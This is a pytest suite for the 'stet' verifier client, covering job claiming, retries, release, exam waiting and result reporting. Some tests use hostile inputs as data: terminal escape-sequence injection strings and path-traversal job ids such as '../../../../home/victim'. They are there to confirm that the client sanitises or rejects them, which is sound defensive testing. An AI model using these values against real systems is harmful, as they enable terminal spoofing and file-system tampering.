"""The parts of the client that stand between a verifier's GPU time and the leaderboard."""

import json
import os

import pytest
import zstandard

from stet import client

REAL_SLIM_RESULT = client.slim_result  # the `loop` fixture below stands in for it


def test_a_downloaded_script_is_decompressed_up_to_the_limit_and_no_further():
    raw = os.urandom(997) * 3000  # ~3 MB that compresses to almost nothing
    blob = zstandard.ZstdCompressor(level=10).compress(raw)
    assert len(blob) < 10_000
    assert client.unzstd(blob, len(raw)) == raw
    assert len(client.unzstd(blob, 1000)) == 1001  # one byte over: enough to know it is too big
    with pytest.raises(zstandard.ZstdError):
        client.unzstd(b"not zstd at all", 1000)


def test_a_result_is_reported_again_while_the_server_is_away(monkeypatch):
    calls = []
    answers = [client.ApiError(503, "try again"), client.ApiError(0, "cannot reach"), {"status": "settled"}]

    def fake_request(method, path, body=None, key=None, raw=False, timeout=120):
        calls.append(path)
        a = answers.pop(0)
        if isinstance(a, Exception):
            raise a
        return a

    monkeypatch.setattr(client, "request", fake_request)
    monkeypatch.setattr(client.time, "sleep", lambda s: None)
    assert client.report("/api/v1/jobs/7/result", {"x": 1}, key=None) == {"status": "settled"}
    assert calls == ["/api/v1/jobs/7/result"] * 3


def test_a_report_that_landed_before_the_error_is_not_an_error(monkeypatch):
    answers = [client.ApiError(503, "try again"), client.ApiError(409, "this job was already done")]
    monkeypatch.setattr(client, "request", lambda *a, **k: (_ for _ in ()).throw(answers.pop(0)))
    monkeypatch.setattr(client.time, "sleep", lambda s: None)
    assert client.report("/api/v1/jobs/7/result", {}, key=None) == {"status": "recorded"}
    # Only "done" means it landed. A refusal heard on the second try is still a refusal,
    # and so is anything else the server has to say about a job that is over.
    for said in ("this job was already refused", "this job was already released", "this entry already has that grade", "this entry has already been edited"):
        answers[:] = [client.ApiError(503, "try again"), client.ApiError(409, said)]
        with pytest.raises(client.ApiError, match=said):
            client.report("/api/v1/jobs/7/result", {}, key=None)


def test_a_refused_report_is_not_retried(monkeypatch):
    answers = [client.ApiError(409, "your baseline differs")]
    monkeypatch.setattr(client, "request", lambda *a, **k: (_ for _ in ()).throw(answers.pop(0)))
    with pytest.raises(client.ApiError):
        client.report("/api/v1/jobs/7/result", {}, key=None)
    assert not answers


# --- what the server says is not taken on trust ---------------------------------------------


def test_text_from_the_server_cannot_drive_the_terminal():
    evil = "tidy\x1b]0;owned\x07\x1b[2J\r\n\u202egnp.exe \x9b31m"
    assert client.clean(evil) == "tidy ]0;owned  [2J   gnp.exe  31m"
    assert client.clean("café 中文 ok") == "café 中文 ok"  # ordinary text is left alone
    assert len(client.clean("x" * 5000)) == 400
    shown = client.table([[evil, "1"]], ["technique", "n"]) + client.editor_label({"owner": "a\x1b[1m", "name": "b\nc", "version": "1\x07"})
    assert not any(ord(ch) < 32 and ch != "\n" or 127 <= ord(ch) < 160 for ch in shown) and shown.count("\n") == 2


class FakeResponse:
    """A server that sends as much as it is asked for, for ever."""

    def __init__(self, body: bytes | None = None):
        self.body, self.asked = body, []

    def __enter__(self):
        return self

    def __exit__(self, *a):
        return False

    def read(self, n=-1):
        self.asked.append(n)
        return self.body if self.body is not None else b"x" * n


def test_an_answer_cut_short_is_asked_for_again_not_taken_for_the_whole(monkeypatch):
    # A connection that closes early hands over what had arrived and raises nothing. The
    # caller would take a truncated script for the wrong bytes and hand its job back.
    short = FakeResponse(b"x" * 1000)
    short.headers = {"Content-Length": "5000"}
    monkeypatch.setattr(client.urllib.request, "urlopen", lambda req, timeout=0: short)
    with pytest.raises(client.ApiError, match="cut short") as e:
        client.request("GET", "/api/v1/scripts/" + "ab" * 32, raw=True, limit=1 << 20)
    assert e.value.status == 0 and not isinstance(e.value, client.WrongBytes)  # status 0: retried like any lost connection
    whole = FakeResponse(b"x" * 1000)
    whole.headers = {"Content-Length": "1000"}
    monkeypatch.setattr(client.urllib.request, "urlopen", lambda req, timeout=0: whole)
    assert client.request("GET", "/api/v1/scripts/" + "ab" * 32, raw=True, limit=1 << 20) == b"x" * 1000


def test_an_answer_is_read_up_to_its_limit_and_no_further(monkeypatch):
    r = FakeResponse()
    monkeypatch.setattr(client.urllib.request, "urlopen", lambda req, timeout=None: r)
    with pytest.raises(client.ApiError, match="more than"):
        client.request("GET", "/api/v1/leaderboard")
    assert r.asked == [client.JSON_LIMIT_BYTES + 1]  # one read, bounded; never read() to the end
    with pytest.raises(client.ApiError, match="more than"):
        client.request("GET", "/api/v1/editors/x/bundle", raw=True, limit=1000)
    assert r.asked[-1] == 1001
    monkeypatch.setattr(client.urllib.request, "urlopen", lambda req, timeout=None: FakeResponse(b"<html>a proxy's error page"))
    with pytest.raises(client.ApiError, match="not JSON"):
        client.request("GET", "/api/v1/season")
    monkeypatch.setattr(client.urllib.request, "urlopen", lambda req, timeout=None: FakeResponse(b'{"ok": 1}'))
    assert client.request("GET", "/api/v1/season") == {"ok": 1}


SHA = "ab" * 32


def a_job(**over):
    job = {"id": 7, "kind": "grade", "round": {"id": "s2-o00001"}, "editor": {"id": SHA, "name": "tidy", "version": 1}, "script": {"sha256": SHA}}
    return {**job, **over}


@pytest.mark.parametrize(
    "bad",
    [
        {"id": "../../../../home/victim"}, {"id": "/home/victim"}, {"id": "7"}, {"id": True}, {"id": 7.0}, {"id": -1}, {"id": None},
        {"kind": "shell"}, {"round": "s2-o00001"}, {"editor": None}, {"script": {"sha256": "../" + SHA}}, {"script": {"sha256": SHA.upper()}},
        {"kind": "edit", "editor": {"id": SHA + "/../x"}}, {"kind": "edit", "editor": {"id": 5}},
    ],
)  # fmt: skip
def test_a_job_is_checked_before_any_of_it_reaches_a_path(bad):
    assert client.check_job(a_job()) == 7 and client.check_job(a_job(kind="edit", script=None)) == 7
    with pytest.raises(ValueError):
        client.check_job(a_job(**bad))
    with pytest.raises(ValueError):
        client.check_job([bad])


@pytest.mark.skipif(os.name == "nt", reason="needs flock")
def test_each_verifier_works_in_a_directory_of_its_own():
    from stet.data import cache_dir

    old = cache_dir() / "verify" / "1234" / "bundle"  # how releases before this one named their work
    old.mkdir(parents=True)
    a, lock_a = client.claim_workdir()
    b, lock_b = client.claim_workdir()  # a second verifier on the same machine
    assert a != b and not old.parent.exists()
    assert a.parent == b.parent == cache_dir() / "verify"
    (a / "job").mkdir(parents=True)
    lock_b.close()
    c, lock_c = client.claim_workdir()
    assert c == b and (a / "job").exists()  # a slot is taken up again only once its holder is gone
    lock_a.close()
    lock_c.close()


# --- the verify loop -------------------------------------------------------------------------


class Stop(Exception):
    pass


FAST_MACHINE = {"gpu": "Test GPU", "gpu_tokens_per_second": 500_000, "cpu_mb_per_second": 500, "cores": 16, "memory_gb": 64, "gpu_memory_gb": 24, "disk_gb": 500, "at": 0}


class Args:
    once = False
    max_jobs = 0
    device = "cpu"
    season = "s2"
    edits = False
    no_sandbox = False
    any_device = True


@pytest.fixture
def loop(monkeypatch):
    """`stet verify` with the server, the GPU and the clock replaced. Returns what happened."""
    import sys
    import types

    from stet import bench, cli, env

    # This machine, as far as `stet verify` can tell, has the season's libraries and is fast
    # enough to run curators. The tests of those checks say otherwise where they need to.
    monkeypatch.setattr(env, "problems", lambda *a, **k: [])
    monkeypatch.setattr(bench, "saved", lambda *a, **k: FAST_MACHINE)
    monkeypatch.setattr(bench, "measure", lambda *a, **k: pytest.fail("the machine's speed was measured in a test"))

    key = client.create_key()
    key.handle = "tester"
    key.save()
    seen = types.SimpleNamespace(claims=[], hellos=[], released=[], reports=[], payloads=[], graded=[], slept=[], forgot=[], interrupt_at=None)

    def interrupt():
        raise KeyboardInterrupt

    seen.interrupt = interrupt

    seen.me = {"account": {"handle": "tester"}, "verifier": {"validated": 0}}

    def request(method, path, body=None, key=None, raw=False, timeout=120, limit=0):
        if path == "/api/v1/season":
            return {"scale": "nano"}
        if path == "/api/v1/me":
            return seen.me
        if path == "/api/v1/jobs/claim":
            seen.hellos.append(body)
            if not seen.claims:
                raise Stop
            return {"job": seen.claims.pop(0), **({"runner": seen.runner.pop(0)} if getattr(seen, "runner", None) else {})}
        if path.endswith("/release"):
            seen.released.append((path, body["reason"]))
            return {}
        raise AssertionError(f"unexpected request: {method} {path}")

    def grade(job, season, scale, device, key, out, work, bases=None):
        seen.graded.append(job["id"])
        outcome = seen.grade.pop(0) if isinstance(seen.grade, list) else seen.grade  # a list: one outcome per try
        if isinstance(outcome, Exception):
            raise outcome
        return outcome or ({"valid": False, "invalid_reason": "bad\x1b[2J script"}, {})

    def sleep(seconds):
        seen.slept.append(seconds)
        if seconds == seen.interrupt_at:
            seen.interrupt()

    def report(path, payload, key, log=None):
        seen.reports.append(path)
        seen.payloads.append(payload)
        if isinstance(seen.report, Exception):
            raise seen.report
        return seen.report

    seen.grade = seen.report = None
    monkeypatch.setitem(sys.modules, "stet.train", types.SimpleNamespace(pick_device=lambda d: types.SimpleNamespace(type="cpu"), hardware_info=lambda d: {}))
    monkeypatch.setattr(cli, "need_torch", lambda: None)
    monkeypatch.setattr(client, "request", request)
    monkeypatch.setattr(client, "report", report)
    monkeypatch.setattr(client, "_grade_job", grade)
    monkeypatch.setattr(client, "_edit_job", lambda *a, **k: pytest.fail("an edit job was run"))
    monkeypatch.setattr(client, "slim_result", lambda result, base: {})
    monkeypatch.setattr(client, "_forget_round", lambda job, season, scale: seen.forgot.append(job["round"]["id"]))
    monkeypatch.setattr(client.time, "sleep", sleep)
    return seen


def test_a_verifier_that_was_not_asked_to_run_edits_never_runs_one(loop, capsys):
    loop.claims = [a_job(kind="edit", script=None)]
    with pytest.raises(SystemExit) as e:
        client.cmd_verify(Args())
    assert e.value.code == 1 and loop.released == [("/api/v1/jobs/7/release", "this verifier does not run edit jobs")]
    assert "edit job" in capsys.readouterr().err and not loop.reports


def test_a_job_with_a_path_for_an_id_touches_nothing(loop, tmp_path):
    from stet.data import cache_dir

    victim = tmp_path / "victim"
    victim.mkdir()
    (victim / "thesis.txt").write_text("three years")
    loop.claims = [a_job(id=str(victim)), a_job(id="../../victim")]
    with pytest.raises(Stop):
        client.cmd_verify(Args())
    assert (victim / "thesis.txt").exists() and not loop.graded and not loop.released
    assert loop.slept == [60, 120]  # it waits, a little longer each time, and asks again
    assert sorted(p.name for p in (cache_dir() / "verify").iterdir()) == ["slot0.lock"]


def test_a_refused_result_is_not_trained_again_and_again(loop, capsys):
    loop.claims = [a_job(id=n) for n in (1, 2, 3, 4)] + [a_job(id=5, round={"id": "s2-o00002"})]
    loop.report = client.ApiError(409, "your corpus for s2-o00001 differs from the round's")
    with pytest.raises(Stop):
        client.cmd_verify(Args())
    # Once more from a clean copy of the round, in case this machine's copy was at fault; then no more of that round.
    assert loop.graded == [1, 2, 5] and loop.forgot == ["s2-o00001", "s2-o00002"]
    assert [p for p, _ in loop.released] == [f"/api/v1/jobs/{n}/release" for n in (1, 2, 3, 4, 5)]
    assert "differs from the round's" in capsys.readouterr().err


def test_a_result_that_arrived_too_late_is_nobodys_fault(loop):
    loop.claims = [a_job(id=n) for n in (1, 2, 3)]
    loop.report = client.ApiError(409, "this entry settled before your result arrived. It earns no credit, and it does not count against you")
    with pytest.raises(Stop):
        client.cmd_verify(Args())
    assert loop.graded == [1, 2, 3] and not loop.forgot


def test_a_job_whose_downloads_fail_is_kept_and_waited_out(loop, capsys):
    from stet.data import FetchError

    # A job handed back is not free: an entry gets a few attempts from the anchors, and a
    # volunteer is offered an entry once. So the job is kept while the network is at fault,
    # and the server gives a verifier the job it already holds each time it asks.
    loop.claims = [a_job(id=1)] * 7 + [a_job(id=2)]
    loop.grade = FetchError("could not fetch crawl-data/x.warc.wet.gz: timed out")
    with pytest.raises(Stop):
        client.cmd_verify(Args())
    assert loop.graded == [1] * 7 + [2]
    # A job is kept for half an hour and not a second longer (60 + 120 + 240 + 480 + 900 s):
    # the server stops waiting for a job it has heard nothing about. Then it goes back, and
    # the wait that follows holds nothing. Handed the same job again, it is kept for half an
    # hour again; a job it has not seen before starts with a short wait.
    assert loop.slept == [60, 120, 240, 480, 900, 1920, 1800, 60]
    # The loop ends here with job 2 still kept (the test's server goes away), and a
    # volunteer hands back whatever it holds on the way out.
    assert loop.released == [("/api/v1/jobs/1/release", "FetchError: could not fetch crawl-data/x.warc.wet.gz: timed out"), ("/api/v1/jobs/2/release", "the verifier stopped")]
    assert "Keeping the job" in capsys.readouterr().err

    # What will be the same next time is handed back at once: bytes that are not what
    # their hash says, or a server that says no.
    for n, final in enumerate((client.WrongBytes("the script the server sent does not match its hash"), client.ApiError(404, "no such script")), 10):
        loop.claims, loop.grade = [a_job(id=n)], final
        with pytest.raises(Stop):
            client.cmd_verify(Args())
        assert loop.released[-1][0] == f"/api/v1/jobs/{n}/release"
    assert len(loop.released) == 4  # each once

    # A verifier asked to do one job does not sit on it.
    loop.claims, loop.grade = [a_job(id=20)], FetchError("timed out")
    args = Args()
    args.once = True
    before = len(loop.released)
    with pytest.raises(SystemExit):
        client.cmd_verify(args)
    assert [p for p, _ in loop.released[before:]] == ["/api/v1/jobs/20/release"]  # once, not once more on the way out


def test_a_job_that_fails_here_is_tried_again_before_it_is_handed_back(loop, capsys):
    # A fault that passes costs a minute, and none of the entry's attempts.
    loop.claims = [a_job(id=1), a_job(id=1)]
    loop.grade = [OSError(28, "No space left on device"), None]
    loop.report = {"status": "recorded"}
    args = Args()
    args.max_jobs = 1
    client.cmd_verify(args)
    assert loop.graded == [1, 1] and loop.slept == [60] and not loop.released and loop.reports == ["/api/v1/jobs/1/result"]
    assert "keeping it and trying again in 1 min" in capsys.readouterr().err

    # One that stays: each job is tried three times, over six minutes, before it goes
    # back. Three jobs of that and it is this machine, not the jobs.
    for seen in (loop.graded, loop.slept, loop.reports):
        seen.clear()
    loop.claims = [a_job(id=n) for n in (1, 1, 1, 2, 2, 2, 3, 3, 3, 4)]
    loop.grade = RuntimeError("CUDA error: device lost")
    with pytest.raises(SystemExit):
        client.cmd_verify(Args())
    assert loop.graded == [1, 1, 1, 2, 2, 2, 3, 3, 3] and loop.slept == [60, 300, 30, 60, 300, 30, 60, 300]
    assert [p for p, _ in loop.released] == [f"/api/v1/jobs/{n}/release" for n in (1, 2, 3)] and "device lost" in loop.released[0][1]
    assert "keep failing on this machine" in capsys.readouterr().err and not loop.reports


def test_stopping_between_two_tries_at_a_job_hands_it_back(loop, capsys):
    loop.claims = [a_job(id=5)]
    loop.grade = RuntimeError("CUDA error: device lost")
    loop.interrupt_at = 60  # Ctrl-C while it waits to try again
    client.cmd_verify(Args())
    assert loop.released == [("/api/v1/jobs/5/release", "interrupted")] and "handed back" in capsys.readouterr().err
    # With no job in hand there is nothing to hand back, and the interrupt is the caller's.
    loop.claims, loop.grade, loop.interrupt_at = [{"id": "not a job"}], None, 60
    with pytest.raises(KeyboardInterrupt):
        client.cmd_verify(Args())
    assert len(loop.released) == 1


@pytest.mark.skipif(os.name == "nt", reason="POSIX signals")
def test_a_volunteer_told_to_stop_hands_its_job_back_as_on_ctrl_c(loop, capsys):
    import signal

    # A closed terminal or a service manager says SIGHUP or SIGTERM, not Ctrl-C. A job left
    # behind by either would hold its place until its time ran out.
    before = signal.getsignal(signal.SIGTERM), signal.getsignal(signal.SIGHUP)
    for n, sig in ((5, signal.SIGTERM), (6, signal.SIGHUP)):
        loop.claims, loop.grade, loop.interrupt_at = [a_job(id=n)], RuntimeError("CUDA error: device lost"), 60
        loop.interrupt = lambda sig=sig: os.kill(os.getpid(), sig)
        client.cmd_verify(Args())
        assert loop.released[-1] == (f"/api/v1/jobs/{n}/release", "interrupted") and "handed back" in capsys.readouterr().err
    assert (signal.getsignal(signal.SIGTERM), signal.getsignal(signal.SIGHUP)) == before  # and the process is left as it was found


@pytest.mark.skipif(os.name == "nt", reason="needs flock")
def test_one_key_runs_one_verifier(loop, capsys):
    held = client.claim_key()
    with pytest.raises(SystemExit):
        client.claim_key()
    err = capsys.readouterr().err
    assert f"process {os.getpid()}" in err and "STET_CONFIG=<another directory> stet login --handle" in err
    # The server would hand a second verifier on this key the first one's job. It does not get as far as asking.
    loop.claims = [a_job()]
    with pytest.raises(SystemExit):
        client.cmd_verify(Args())
    assert not loop.graded and len(loop.claims) == 1
    held.close()
    with pytest.raises(Stop):
        client.cmd_verify(Args())
    assert loop.graded == [7]
    client.claim_key().close()  # and a verifier that has stopped leaves the key free


def test_what_a_grade_prints_is_cleaned_and_counted(loop, capsys):
    loop.claims = [a_job()]
    loop.report = {"status": "recorded\x1b[31m", "message": "thanks\x07"}
    args = Args()
    args.max_jobs = 1
    client.cmd_verify(args)
    err = capsys.readouterr().err
    assert "\x1b[2J" not in err and "\x07" not in err and "recorded" in err and loop.reports == ["/api/v1/jobs/7/result"]


def test_a_valid_grade_is_reported_and_printed_and_the_verifier_carries_on(loop, capsys):
    # What a season 1 grade gives: item scores and their mean. A verifier that fell over here,
    # after reporting, ended every rented machine after a grade or two.
    loop.claims = [a_job(), a_job()]
    loop.grade = ({"valid": True, "exam": {"items": 2, "mean": -5.1, "item_scores": [-5.0, -5.2]}},
                  {"exam": {"items": 2, "mean": -5.3, "item_scores": [-5.2, -5.4]}})
    loop.report = {"status": "recorded"}
    args = Args()
    args.max_jobs = 2
    client.cmd_verify(args)
    err = capsys.readouterr().err
    assert loop.reports == ["/api/v1/jobs/7/result"] * 2 and "exam mean -5.1000" in err and "+0.2000" in err


def test_a_grade_handed_before_the_exam_trains_first_and_sits_it_once_posted(monkeypatch, tmp_path):
    # An exam is posted a little after its draw, or later when the examiner is late. A grader
    # handed its script before then trains both students while it waits, and only sits the exam
    # once it is posted.
    pytest.importorskip("torch")
    import hashlib
    import types

    from stet import cli, data, grade, pipeline
    from stet.spec import load_season, practice_round

    season = load_season("s2")
    rnd = practice_round(season, 1)
    script = b'{"doc": 1}\n'
    sha = hashlib.sha256(script).hexdigest()
    digest = "d1" * 32
    seen = []
    polls = iter([{"status": "open"}, {"status": "open"}, {"status": "open", "exam_digest": digest}])

    def request(method, path, **kw):
        if path.startswith("/api/v1/scripts/"):
            return zstandard.ZstdCompressor().compress(script)
        assert path == f"/api/v1/rounds/{rnd.id}"
        seen.append("poll")
        return {"round": {"id": rnd.id, **next(polls)}}

    monkeypatch.setattr(client, "request", request)
    monkeypatch.setattr(client, "EXAM_POLL", 0)
    monkeypatch.setattr(client, "_job_round", lambda season, job, out: rnd)
    monkeypatch.setattr(client, "fetch_exam", lambda r, key: seen.append(("fetch", r.exam_digest)))
    monkeypatch.setattr(pipeline, "train_baseline", lambda r, *a, **k: seen.append("train baseline") or "B")
    monkeypatch.setattr(pipeline, "train_round", lambda r, s, path, **k: seen.append(("train", path.read_bytes())) or "S")
    monkeypatch.setattr(pipeline, "_cached", lambda path: None)
    monkeypatch.setattr(pipeline, "baseline_path", lambda r, s, d: tmp_path / "base.json")
    monkeypatch.setattr(pipeline, "sit_baseline", lambda t, r, s: seen.append(("sit", t, r.exam_digest)) or {"exam": {"mean": -5.3}})
    monkeypatch.setattr(grade, "sit_exam", lambda t, r, s, exam: seen.append(("sit", t, r.exam_digest)) or {"valid": True})
    monkeypatch.setattr(data, "round_exam", lambda r, s: [])
    device = types.SimpleNamespace(type="cuda")
    result, base = client._grade_job(a_job(script={"sha256": sha}), season, season.scale("nano"), device, None, cli.Out(quiet=True), tmp_path / "work")
    assert seen == ["train baseline", ("train", script), "poll", "poll", "poll", ("fetch", digest), ("sit", "B", digest), ("sit", "S", digest)]
    assert result == {"valid": True} and base == {"exam": {"mean": -5.3}}


def test_grades_trained_before_the_exam_share_one_unedited_student(monkeypatch, tmp_path):
    pytest.importorskip("torch")
    import dataclasses
    import hashlib
    import types

    from stet import cli, data, grade, pipeline
    from stet.spec import load_season, practice_round

    season = load_season("s2")
    rnd = practice_round(season, 1)
    scripts = [b'{"doc": 1}\n', b'{"doc": 2}\n']
    seen, cached = [], {}

    def request(method, path, **kw):
        for sc in scripts:
            if path == f"/api/v1/scripts/{hashlib.sha256(sc).hexdigest()}":
                return zstandard.ZstdCompressor().compress(sc)
        raise AssertionError(path)

    def sit_baseline(t, r, s):
        seen.append(("sit", t, r.exam_digest))
        cached["base"] = {"exam": {"mean": -5.3}}
        return cached["base"]

    monkeypatch.setattr(client, "request", request)
    monkeypatch.setattr(client, "_job_round", lambda season, job, out: rnd)
    monkeypatch.setattr(client, "fetch_exam", lambda r, key: seen.append(("fetch", r.exam_digest)))
    monkeypatch.setattr(pipeline, "train_baseline", lambda r, *a, **k: seen.append("train baseline") or "B")
    monkeypatch.setattr(pipeline, "train_round", lambda r, s, path, **k: seen.append(("train", path.read_bytes())) or path.read_bytes())
    monkeypatch.setattr(pipeline, "_cached", lambda path: cached.get("base"))
    monkeypatch.setattr(pipeline, "baseline_path", lambda r, s, d: tmp_path / "base.json")
    monkeypatch.setattr(pipeline, "sit_baseline", sit_baseline)
    monkeypatch.setattr(grade, "sit_exam", lambda t, r, s, exam: seen.append(("sit", t, r.exam_digest)) or {"valid": True})
    monkeypatch.setattr(data, "round_exam", lambda r, s: [])
    device, bases, out = types.SimpleNamespace(type="cuda"), {}, cli.Out(quiet=True)
    waiting = [client._grade_job(a_job(id=n, script={"sha256": hashlib.sha256(sc).hexdigest()}), season, season.scale("nano"), device, None, out, tmp_path / "work", bases=bases)
               for n, sc in enumerate(scripts)]  # fmt: skip
    assert all(isinstance(p, client.Pending) for p in waiting) and seen == ["train baseline", ("train", scripts[0]), ("train", scripts[1])]
    digest = "d1" * 32
    seen.clear()
    for p in waiting:
        p.rnd = dataclasses.replace(p.rnd, exam_digest=digest)
        assert client._sit(p, bases, None, season.scale("nano")) == ({"valid": True}, {"exam": {"mean": -5.3}})
    assert seen == [("fetch", digest), ("sit", "B", digest), ("sit", scripts[0], digest), ("fetch", digest), ("sit", scripts[1], digest)]


def test_a_job_asks_for_the_baseline_unless_it_says_it_does_not():
    # A server from before a few machines measured a round's baseline says nothing, and every
    # grader measured it then. Only a plain false is taken for one.
    assert client.wants_baseline(a_job()) and client.wants_baseline(a_job(baseline=True))
    assert client.wants_baseline(a_job(baseline=None)) and client.wants_baseline(a_job(baseline="false")) and client.wants_baseline(a_job(baseline=0))
    assert not client.wants_baseline(a_job(baseline=False))


def test_a_grade_not_asked_for_the_baseline_trains_and_sits_its_own_student_alone(monkeypatch, tmp_path):
    # Four machines measure a round's unedited baseline. Any other trains one student for a
    # grade, not two, and sends what it has on disk for the round: usually nothing.
    pytest.importorskip("torch")
    import dataclasses
    import hashlib
    import types

    from stet import cli, data, grade, pipeline
    from stet.spec import load_season, practice_round

    season = load_season("s2")
    early = practice_round(season, 1)
    digest = "d1" * 32
    posted = dataclasses.replace(early, exam_digest=digest)
    script = b'{"doc": 1}\n'
    sha = hashlib.sha256(script).hexdigest()
    seen, cached, rnd = [], {}, {"now": early}

    def unedited(*a, **k):
        pytest.fail("the unedited corpus was trained on or sat by a machine not asked for it")

    monkeypatch.setattr(client, "request", lambda method, path, **kw: zstandard.ZstdCompressor().compress(script))
    monkeypatch.setattr(client, "_job_round", lambda season, job, out: rnd["now"])
    monkeypatch.setattr(client, "fetch_exam", lambda r, key: seen.append(("fetch", r.exam_digest)))
    for name in ("baseline", "train_baseline", "sit_baseline"):
        monkeypatch.setattr(pipeline, name, unedited)
    monkeypatch.setattr(pipeline, "train_round", lambda r, s, path, **k: seen.append(("train", path.read_bytes())) or "S")
    monkeypatch.setattr(pipeline, "grade_round", lambda r, s, path, **k: seen.append(("grade", path.read_bytes())) or {"valid": True})
    monkeypatch.setattr(pipeline, "_cached", lambda path: cached.get("base"))
    monkeypatch.setattr(pipeline, "baseline_path", lambda r, s, d: tmp_path / "base.json")
    monkeypatch.setattr(grade, "sit_exam", lambda t, r, s, exam: seen.append(("sit", t, r.exam_digest)) or {"valid": True})
    monkeypatch.setattr(data, "round_exam", lambda r, s: [])
    device, out, scale = types.SimpleNamespace(type="cuda"), cli.Out(quiet=True), season.scale("nano")
    job = a_job(script={"sha256": sha}, baseline=False)

    # Before the exam: one pass, and once it is posted one student to sit.
    bases = {}
    p = client._grade_job(job, season, scale, device, None, out, tmp_path / "work", bases=bases)
    assert isinstance(p, client.Pending) and seen == [("train", script)] and bases == {}
    p.rnd = posted
    assert client._sit(p, bases, None, scale) == ({"valid": True}, None)
    assert seen == [("train", script), ("fetch", digest), ("sit", "S", digest)]

    # After it: the same, in one go.
    seen.clear()
    rnd["now"] = posted
    assert client._grade_job(job, season, scale, device, None, out, tmp_path / "work", bases=bases) == ({"valid": True}, None)
    assert seen == [("fetch", digest), ("grade", script)]

    # A machine that has the round's baseline on disk, from a job that did ask, sends it.
    cached["base"] = {"valid": True, "exam": {"mean": -5.3}}
    assert client._grade_job(job, season, scale, device, None, out, tmp_path / "work", bases=bases) == ({"valid": True}, cached["base"])
    assert client._sit(p, bases, None, scale) == ({"valid": True}, cached["base"])


def test_a_grade_with_no_baseline_is_reported_without_one(loop, monkeypatch, capsys):
    result = {
        "harness": "0.5.0", "season": "s2", "season_digest": "ee" * 32, "scale": "nano", "corpus_sha256": "c0" * 32, "exam_sha256": "d1" * 32,
        "script_sha256": SHA, "valid": True, "round": {"id": "s2-o00001"}, "script": {"script_sha256": SHA, "passes": 1.4},
        "exam": {"items": 2, "mean": -5.1, "item_scores": [-5.0, -5.2]},
        "train": {"seconds": 30.0, "tokens_per_second": 1e5, "final_train_loss": 5.0, "curve": [[1, 9.0], [50, 6.0]]},
    }  # fmt: skip
    base = {"exam": {"items": 2, "mean": -5.3, "item_scores": [-5.2, -5.4]}}
    monkeypatch.setattr(client, "slim_result", REAL_SLIM_RESULT)
    loop.claims = [a_job(id=1, baseline=False), a_job(id=2, baseline=True)]
    loop.grade = [(result, None), (result, base)]
    loop.report = {"status": "recorded"}
    args = Args()
    args.max_jobs = 2
    client.cmd_verify(args)
    without, with_one = loop.payloads
    assert "baseline" not in without and without["exam"] == {"mean": -5.1, "item_scores": [-5.0, -5.2]}
    assert with_one["baseline"] == {"mean": -5.3, "item_scores": [-5.2, -5.4]}
    assert {k: v for k, v in with_one.items() if k != "baseline"} == without
    err = capsys.readouterr().err
    assert "exam mean -5.1000 · scored against the round's baseline" in err and "baseline -5.3000" in err and "+0.2000" in err


def test_a_grader_says_it_trains_before_the_exam(loop):
    loop.claims = [a_job()]
    loop.grade = ({"valid": True, "exam": {"items": 2, "mean": -5.1, "item_scores": [-5.0, -5.2]}},
                  {"exam": {"items": 2, "mean": -5.3, "item_scores": [-5.2, -5.4]}})
    loop.report = {"status": "recorded"}
    args = Args()
    args.max_jobs = 1
    client.cmd_verify(args)
    assert loop.hellos and all(h.get("early") is True for h in loop.hellos)


def test_a_grader_says_how_fast_it_measured_itself_even_when_it_runs_no_curators(loop, monkeypatch):
    from stet import bench

    loop.claims = [a_job()]
    loop.report = {"status": "recorded"}
    args = Args()
    args.max_jobs = 1
    client.cmd_verify(args)
    assert loop.hellos and all(h["edits"] is False and h["hardware"]["bench"] == {k: FAST_MACHINE[k] for k in client.BENCH_SAID} for h in loop.hellos)
    # Never measured, or the measurement cannot be read: it asks for work all the same.
    for saved in (lambda *a, **k: None, lambda *a, **k: 1 / 0):
        monkeypatch.setattr(bench, "saved", saved)
        loop.hellos.clear()
        loop.claims = [a_job()]
        client.cmd_verify(args)
        assert loop.hellos and all("bench" not in h["hardware"] for h in loop.hellos)


def early_loop(loop, monkeypatch, looks):
    """The loop, with grades handed before the exam trained into Pendings (stet 0.4.4), and the
    exam's posting as `looks` says, one look at a time."""
    import types

    rnd = types.SimpleNamespace(id="s2-o00001", exam_digest="")
    posted = types.SimpleNamespace(id="s2-o00001", exam_digest="d1" * 32)
    loop.sat, loop.looks = [], list(looks)

    def grade(job, season, scale, device, key, out, work, bases=None):
        assert bases is not None
        loop.graded.append(job["id"])
        bases.setdefault(rnd.id, "B")
        return client.Pending(job, rnd, types.SimpleNamespace(result={"train": {"seconds": 600.0}}), device)

    def exam_now(r):
        return posted if loop.looks.pop(0) else None

    def sit(p, bases, key, scale):
        assert p.rnd is posted and bases.get(p.rnd.id) == "B"
        loop.sat.append(p.job["id"])
        return {"valid": True, "exam": {"items": 2, "mean": -5.1, "item_scores": [-5.0, -5.2]}}, {"exam": {"items": 2, "mean": -5.3, "item_scores": [-5.2, -5.4]}}

    monkeypatch.setattr(client, "_grade_job", grade)
    monkeypatch.setattr(client, "exam_now", exam_now)
    monkeypatch.setattr(client, "_sit", sit)
    return loop


def test_trained_grades_wait_for_the_exam_while_the_machine_takes_another(loop, monkeypatch):
    early_loop(loop, monkeypatch, [False, False, True, True])
    loop.claims = [a_job(id=1), a_job(id=2), None]
    loop.report = {"status": "recorded"}
    with pytest.raises(Stop):
        client.cmd_verify(Args())
    # It asks again at once, naming what it has trained and how long a pass took it; with
    # nothing more for it, it looks at the exam now and then, and sits both once it is posted.
    assert [h["trained"] for h in loop.hellos] == [[], [1], [1, 2], []]
    assert "pass_seconds" not in loop.hellos[0] and all(h["pass_seconds"] == 600.0 for h in loop.hellos[1:])
    assert loop.graded == [1, 2] and loop.sat == [1, 2] and loop.slept == [client.EXAM_POLL]
    assert loop.reports == ["/api/v1/jobs/1/result", "/api/v1/jobs/2/result"] and not loop.released


def test_a_verifier_kept_to_one_job_takes_no_second_while_it_waits(loop, monkeypatch):
    early_loop(loop, monkeypatch, [False, True])
    loop.claims = [a_job(id=1)]
    loop.report = {"status": "recorded"}
    args = Args()
    args.max_jobs = 1
    client.cmd_verify(args)
    assert len(loop.hellos) == 1 and loop.sat == [1] and loop.reports == ["/api/v1/jobs/1/result"]


def test_a_server_that_hands_back_a_trained_grade_is_waited_out(loop, monkeypatch):
    # A server older than the client hands a verifier the job it holds, trained or not.
    early_loop(loop, monkeypatch, [False, True])
    loop.claims = [a_job(id=1), a_job(id=1)]
    loop.report = {"status": "recorded"}
    with pytest.raises(Stop):
        client.cmd_verify(Args())
